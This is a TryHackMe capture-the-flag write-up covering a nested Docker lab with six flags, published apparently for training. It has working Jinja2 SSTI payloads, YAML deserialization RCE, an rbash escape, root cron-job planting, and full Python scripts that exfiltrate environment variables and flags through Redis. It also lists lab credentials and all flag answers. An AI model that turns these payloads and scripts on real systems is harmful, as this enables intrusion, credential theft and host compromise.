


# TryHackMe: SQ6 – The Matryoshka (Full Writeup)

**Difficulty:** Hard  
**Category:** Docker Nesting, Web Exploitation, YAML Deserialization, Privilege Escalation  
**Target IP:** `10.113.142.107` (Dynamic)  
**Goal:** Retrieve 6 flags and complete the "Cypher Stream" telemetry chain.

---

## 📖 Executive Summary
The target is a nested Docker environment simulating a telemetry pipeline (`drop -> collector -> builder`) and a downstream gate/orchestrator infrastructure. The room heavily uses **port/role scrambling** and **decoys** (honeypots). The attack chain:
1. **Portal SSTI** (Jinja2) → RCE in Portal container → Flag 1.
2. **YAML Deserialization** in Builder via FTP upload → RCE as root in Builder → Flag 2.
3. **Gate rbash Escape** via `vi` → SUID binary → Flag 3.
4. **Redis Side Flag** → Flag 4.
5. **Orchestrator `/deploy` API** (mounted `/host`) → Flag 5.
6. **AppArmor Bypass** via host cron job → Flag 6.

---

## 1. Reconnaissance & Port Scrambling

We start with a full TCP scan:

```bash
nmap -Pn -T5 -p- 10.113.142.107
```

*(Note: A `-T5` scan may miss some ports; verify critical ones with a slower scan.)*

### Full Nmap Scan Results

```text
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
25/tcp   open  smtp
80/tcp   open  http
443/tcp  open  https
1433/tcp open  ms-sql-s
1500/tcp open  vlsi-lm
1501/tcp open  sas-3
1503/tcp open  imtc-mcs
1521/tcp open  oracle
1524/tcp open  ingreslock
1533/tcp open  virtual-places
2121/tcp open  ccproxy-ftp
2222/tcp open  EtherNetIP-1
2301/tcp open  compaqdiag
2323/tcp open  3d-nfsd
3000/tcp open  ppp
3306/tcp open  mysql
4111/tcp open  xgrid
4125/tcp open  rww
4126/tcp open  ddrepl
4129/tcp open  nuauth
5432/tcp open  postgresql
5730/tcp open  unieng
6667/tcp open  irc
8008/tcp open  http
8080/tcp open  http-proxy
8082/tcp open  blackice-alerts
8443/tcp open  https-alt
8888/tcp open  sun-answerbook
9090/tcp open  zeus-admin
9200/tcp open  wap-wsp
```

**Important:** Many of these are decoys (fake Python HTTP servers, honeypots). For example, port 22 is a fake vsftpd 2.3.4 honeypot.

We confirm the real critical ports with a targeted scan:

```bash
nmap -Pn -p 4117,5723,2341 10.113.142.107
```

**Confirmed Open:**
- `2341/tcp` – Redis cache (external)
- `4117/tcp` – Gate SSH
- `5723/tcp` – Cypher Relay Portal (SSTI)

Also, `21/tcp` and `7319/tcp` are open for FTP:
```bash
nmap -Pn -p 21,7319 10.113.142.107
```

---

## 2. Flag 1 — Portal Jinja2 SSTI

The Operator Portal at port **5723** has a `/status` endpoint with a `node` parameter reflected in a Flask `render_template_string()` call.

**Test for SSTI:**
```bash
curl -G --data-urlencode 'node={{7*7}}' "http://10.113.142.107:5723/status"
```
Returns `49` → confirms Jinja2 injection.

**Read Flag 1 (`/app/flag.txt`):**
```bash
curl -G --data-urlencode "node={{cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read()}}" \
  "http://10.113.142.107:5723/status"
```
**Flag 1:** `THM{the_portal_was_only_the_first_wall}`

**Read pipeline config (`/etc/relay/pipeline.conf`):**
```bash
curl -G --data-urlencode "node={{cycler.__init__.__globals__.os.popen('cat /etc/relay/pipeline.conf').read()}}" \
  "http://10.113.142.107:5723/status"
```
**Output:**
```
[ingest]
drop    = dropbox:21   ; anonymous FTP, villager telemetry
collect = collector    ; normalises drops into /ingest/normalized
build   = builder      ; compiles manifests from normalized/manifests
```

---

## 3. Flag 2 — Builder: YAML Deserialization

### 3.1 Understand the Pipeline
- **FTP (`dropbox`)**: Anonymous FTP on external port **7319** (also port 21).
- **Collector**: Reads `.log` files from FTP root. Format: `timestamp|source|message`. If `source` is an **absolute path**, it writes `message` directly to that path.
- **Builder**: Watches `/ingest/normalized/manifests/*.yml` and uses `yaml.load(..., Loader=yaml.Loader)` (full loader → RCE).

### 3.2 Exfil Channel
The Builder container has **no direct internet/egress**, but it can reach the internal **Redis cache** at `172.18.0.9:6379` (the exact IP can vary). Redis is also mapped to external port **2341**.

Our exploit:
1. Portal RCE → upload a malicious `.log` to internal FTP (`172.18.0.6:21`).
2. Collector places the YAML into `/ingest/normalized/manifests/`.
3. Builder deserializes YAML → executes Python → writes flag to Redis key `zloot`.
4. We read `zloot` from external Redis port `2341`.

### 3.3 Scripts Used

**Step A: Portal-side Python to find internal IPs and write payload (`smash.py` logic):**

We used a portal-side script to sweep `172.18.0.0/24` for FTP and Redis:
```python
import socket, ftplib, io, base64

res = {}
def tcp(ip, p):
    try:
        s = socket.socket(); s.settimeout(0.4); s.connect((ip, p)); s.close(); return True
    except: return False

drop = None; cache = None
for h in range(1, 20):
    ip = f"172.18.0.{h}"
    if tcp(ip, 6379): cache = ip
    if tcp(ip, 21):
        try:
            f = ftplib.FTP(); f.connect(ip, 21, timeout=5); f.login(); f.set_pasv(True)
            it = []; f.retrlines("NLST", it.append)
            if any(("incoming" in x or "processed" in x or "sample" in x) for x in it):
                drop = ip
            f.quit()
        except: pass
print(f"DROP={drop} CACHE={cache}")
```
Result: `DROP=172.18.0.6`, `CACHE=172.18.0.7`.

**Step B: Builder-side Python script (executed via YAML deser):**
```python
import subprocess, socket

# Read flag and environment
f = subprocess.getoutput("cat /opt/build/flag.txt")
d = f.encode()

# Write to Redis
s = socket.socket(); s.settimeout(6); s.connect(('172.18.0.7', 6379))
key = b'flag2'
s.sendall(b'*3\r\n$3\r\nSET\r\n$' + str(len(key)).encode() + b'\r\n' + key + b'\r\n$' + str(len(d)).encode() + b'\r\n' + d + b'\r\n')
s.recv(100); s.close()
```

**Step C: The YAML payload and FTP log:**
```python
yaml_payload = '!!python/object/apply:os.system ["echo <base64_script> | base64 -d | python3"]'
log_line = f"2026-01-01T00:00:00|/ingest/normalized/manifests/f2.yml|{yaml_payload}\n"
```

Upload via FTP:
```python
ftp = ftplib.FTP()
ftp.connect('172.18.0.6', 21)
ftp.login()
ftp.storbinary('STOR f2.log', io.BytesIO(log_line.encode()))
ftp.quit()
```

**Step D: Read from external Redis:**
```bash
redis-cli -h 10.113.142.107 -p 2341 GET flag2
```
**Flag 2:** `THM{the_stream_compiles_what_you_feed_it}`

**Bonus — Gate credentials from Builder ENV:**
```
RELAY_DEPLOY_USER=relay
RELAY_DEPLOY_PASS=CypherStream2026!
RELAY_DEPLOY_HOST=gate
```

---

## 4. Flag 3 — Gate: rbash Escape

SSH to the gate container:
```bash
ssh relay@10.113.142.107 -p 4117
# Password: CypherStream2026!
```

You land in `/bin/rbash` with a restricted `PATH` (`~/bin`). Allowed commands: `cat, echo, id, ls, pwd, vi, whoami`.

We use `vi` to escape:
```
vi
:set shell=/bin/sh
:! /usr/local/bin/relay-token
```
The SUID binary reads `/opt/gate/flag.txt` and prints:
**Flag 3:** `THM{a_shell_that_isnt_a_shell}`

Press `Enter`, then `:q!` to exit vi.

---

## 5. Flag 4 — Redis Side Flag

From Kali (or any machine reaching port 2341):
```bash
redis-cli -h 10.113.142.107 -p 2341 KEYS '*'
redis-cli -h 10.113.142.107 -p 2341 GET cypher:side_flag
```
**Flag 4:** `THM{nothing_in_this_town_is_where_it_should_be}`

---

## 6. Flag 5 — Orchestrator Host Mount

### 6.1 Escape rbash to Real Shell
Inside the gate's `rbash`, run `vi` again. In vi:
```
:set shell=/bin/sh
:!/bin/sh
```
You now have a real `/bin/sh` prompt. Set the full PATH:
```bash
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

### 6.2 Access Orchestrator
The gate has a second interface on `172.20.0.0/16`. The orchestrator (`Cypher Relay deploy runner`) runs at `172.20.0.2:8000` and accepts shell commands in `POST /deploy`.

Read the host flag:
```bash
curl -s http://172.20.0.2:8000/deploy -d 'id; cat /host/root/host_root.flag'
```
Output:
```
uid=0(root) gid=0(root) groups=...
THM{the_socket_was_the_skeleton_key}
```
**Flag 5:** `THM{the_socket_was_the_skeleton_key}`

---

## 7. Flag 6 — AppArmor Bypass via Host Cron

The deploy container runs as root but is confined by an AppArmor profile (`relay-deploy`) that blocks reading `/host/opt/relay/vault/`. However, `/host` is mounted read-write.

### 7.1 Write a Host Cron Job
Use the orchestrator `/deploy` endpoint to write a cron job:
```bash
curl -s http://172.20.0.2:8000/deploy -d 'echo -e "* * * * * root cat /opt/relay/vault/flag.txt > /opt/relay/zleak 2>/dev/null; chmod 644 /opt/relay/zleak\n" > /host/etc/cron.d/zrelay'
```

*Note: Use `echo -e` to interpret `\n`. A `printf` without proper escaping wrote literal `\n` and the cron job failed.*

### 7.2 Wait for Cron
Wait 60–70 seconds for the host's cron daemon to pick up the job.

### 7.3 Read the Vault Flag
```bash
curl -s http://172.20.0.2:8000/deploy -d 'cat /host/opt/relay/zleak'
```
Output:
```
THM{root_in_a_box_is_not_root_on_the_mountain}
```
**Flag 6:** `THM{root_in_a_box_is_not_root_on_the_mountain}`

### 7.4 Cleanup
```bash
curl -s http://172.20.0.2:8000/deploy -d 'rm -f /host/etc/cron.d/zrelay /host/opt/relay/zleak'
```

---

## 🏁 All 6 Flags Summary

| # | Location | Flag |
|---|---|---|
| 1 | Portal (`/app/flag.txt`) | `THM{the_portal_was_only_the_first_wall}` |
| 2 | Builder (`/opt/build/flag.txt`) | `THM{the_stream_compiles_what_you_feed_it}` |
| 3 | Gate (`/opt/gate/flag.txt` via SUID) | `THM{a_shell_that_isnt_a_shell}` |
| 4 | Redis (`cypher:side_flag`) | `THM{nothing_in_this_town_is_where_it_should_be}` |
| 5 | Host mount (`/host/root/host_root.flag`) | `THM{the_socket_was_the_skeleton_key}` |
| 6 | AppArmor bypass (`/opt/relay/vault/flag.txt`) | `THM{root_in_a_box_is_not_root_on_the_mountain}` |

---

##  Full Scripts Used

### `exploit.py` (Initial Recon & Builder Exploit)
```python
#!/usr/bin/env python3
import sys, subprocess, base64, socket, time, urllib.parse, urllib.request

IP = sys.argv[1] if len(sys.argv) > 1 else "10.113.142.107"
HOSTPORTS = [2341,1433,3306,5432,6667,8008,8080,8082,8888,8929,9090,9200,9443,3000,8443,25,5723,4117,2222]

def find_portal():
    for p in [5723] + [x for x in HOSTPORTS if x != 5723]:
        try:
            u = f"http://{IP}:{p}/status?node={urllib.parse.quote('HX{{7*7}}')}"
            b = urllib.request.urlopen(u, timeout=6).read().decode("latin1", "replace")
            if "HX49" in b:
                return p
        except:
            pass
    return None

def mkrce(pp):
    B = f"http://{IP}:{pp}/status"
    def rce(cmd):
        c = base64.b64encode(cmd.encode()).decode()
        pl = "{{ lipsum.__globals__.os.popen('echo %s|base64 -d|sh 2>&1|base64 -w0').read() }}" % c
        u = B + "?node=" + urllib.parse.quote(pl)
        try:
            b = urllib.request.urlopen(u, timeout=25).read().decode("latin1", "replace")
            import re
            m = re.search(r"<b>(.*?)</b>: no record", b, re.S)
            if m:
                try:
                    return base64.b64decode(m.group(1)).decode("latin1", "replace")
                except:
                    return m.group(1)
        except Exception as e:
            return "RCE_ERR %s" % e
        return ""
    return rce

# Portal-side Python: sweep network, write builder payload
PORTAL_PY = r'''
import socket, ftplib, io, base64, threading
res = {}
def tcp(ip, p):
    try:
        s = socket.socket(); s.settimeout(0.4); s.connect((ip, p)); s.close(); return True
    except: return False

drop = None; cache = None
for h in range(1, 20):
    ip = f"172.18.0.{h}"
    if tcp(ip, 6379): cache = ip
    if tcp(ip, 21):
        try:
            f = ftplib.FTP(); f.connect(ip, 21, timeout=5); f.login(); f.set_pasv(True)
            it = []; f.retrlines("NLST", it.append)
            if any(("incoming" in x or "processed" in x or "sample" in x) for x in it):
                drop = ip
            f.quit()
        except: pass
print(f"DROP={drop} CACHE={cache}")
if drop and cache:
    exf = (
        "import subprocess, socket\n"
        "f = subprocess.getoutput(\"echo ==ENV==;env;echo ==FLAGS==;find / -iname '*flag*' 2>/dev/null|grep -vE 'proc|sys|usr/lib|usr/share';echo ==CAT==;cat /root/flag.txt /flag.txt /app/flag.txt /app/flag2.txt 2>/dev/null;echo ==DEPLOY==;ls -la /app/deploy;cat /app/deploy/* 2>/dev/null;echo ==BUILDER==;cat /app/builder.py\")\n"
        "d = f.encode()\n"
        "s = socket.socket(); s.settimeout(5); s.connect(('%s', 6379))\n"
        "s.sendall(b'*3\\r\\n$3\\r\\nSET\\r\\n$5\\r\\nzloot\\r\\n$' + str(len(d)).encode() + b'\\r\\n' + d + b'\\r\\n'); s.recv(100); s.close()\n"
    ) % cache
    b64 = base64.b64encode(exf.encode()).decode()
    y = '!!python/object/apply:os.system ["echo ' + b64 + '|base64 -d|python3"]'
    f = ftplib.FTP(); f.connect(drop, 21, timeout=8); f.login(); f.set_pasv(True)
    f.storbinary("STOR zpwn.log", io.BytesIO(("2026-01-01T00:00:00|/ingest/normalized/manifests/p.yml|" + y + "\n").encode()))
    f.quit(); print("PAYLOAD_WRITTEN")
'''

def main():
    pp = find_portal()
    print("[*] portal port:", pp)
    if not pp:
        print("no portal"); return
    rce = mkrce(pp)
    print("[*] id:", rce("id").strip())
    b64 = base64.b64encode(PORTAL_PY.encode()).decode()
    out = rce("echo %s|base64 -d>/tmp/pp.py; python3 /tmp/pp.py" % b64)
    print("[*] portal-side:", out.strip())
    # Then read from Redis external port 2341 for 'zloot'
    # ... (omitted for brevity; see flag2.py below)

if __name__ == "__main__":
    main()
```

### `flag2.py` (Builder flag exfil)
```python
#!/usr/bin/env python3
import base64, socket, time, ftplib, io, urllib.parse, urllib.request, re

TARGET = "10.113.142.107"
DROP = "172.18.0.6"
CACHE_INT = "172.18.0.7"
REDIS_EXT = 2341

def rce(cmd):
    B = f"http://{TARGET}:5723/status"
    c = base64.b64encode(cmd.encode()).decode()
    pl = "{{ lipsum.__globals__.os.popen('echo %s|base64 -d|sh 2>&1|base64 -w0').read() }}" % c
    b = urllib.request.urlopen(B + "?node=" + urllib.parse.quote(pl), timeout=25).read().decode("latin1", "replace")
    m = re.search(r"<b>(.*?)</b>: no record", b, re.S)
    if m:
        try:
            return base64.b64decode(m.group(1)).decode("latin1", "replace")
        except:
            return m.group(1)
    return ""

builder_py = f"""
import subprocess, socket
d = subprocess.getoutput("cat /opt/build/flag.txt").encode()
s = socket.socket(); s.settimeout(6); s.connect(('{CACHE_INT}', 6379))
key = b'flag2'
s.sendall(b'*3\\r\\n$3\\r\\nSET\\r\\n$' + str(len(key)).encode() + b'\\r\\n' + key + b'\\r\\n$' + str(len(d)).encode() + b'\\r\\n' + d + b'\\r\\n')
s.recv(100); s.close()
"""
b64 = base64.b64encode(builder_py.encode()).decode()
yaml_payload = f'!!python/object/apply:os.system ["echo {b64}|base64 -d|python3"]'
log_line = f"2026-01-01T00:00:00|/ingest/normalized/manifests/f2.yml|{yaml_payload}\n"

portal_py = f"""
import ftplib, io
f = ftplib.FTP(); f.connect('{DROP}', 21, timeout=8); f.login(); f.set_pasv(True)
f.storbinary('STOR f2.log', io.BytesIO({log_line!r}.encode()))
f.quit(); print('WROTE')
"""
pb64 = base64.b64encode(portal_py.encode()).decode()
print("[*]", rce(f"echo {pb64}|base64 -d>/tmp/f2.py; python3 /tmp/f2.py").strip())

def rget(key):
    s = socket.socket(); s.settimeout(4); s.connect((TARGET, REDIS_EXT))
    kb = key.encode()
    s.sendall(b"*2\r\n$3\r\nGET\r\n$" + str(len(kb)).encode() + b"\r\n" + kb + b"\r\n")
    time.sleep(0.2); r = b""
    while True:
        try:
            s.settimeout(1.2); d = s.recv(65536)
            if not d: break
            r += d
        except: break
    s.close()
    return None if r.startswith(b"$-1") else (r.split(b"\r\n", 1)[1] if b"\r\n" in r else r).decode("latin1", "replace")

for i in range(20):
    time.sleep(3)
    v = rget("flag2")
    if v:
        print("FLAG2:", v)
        break
```

---



















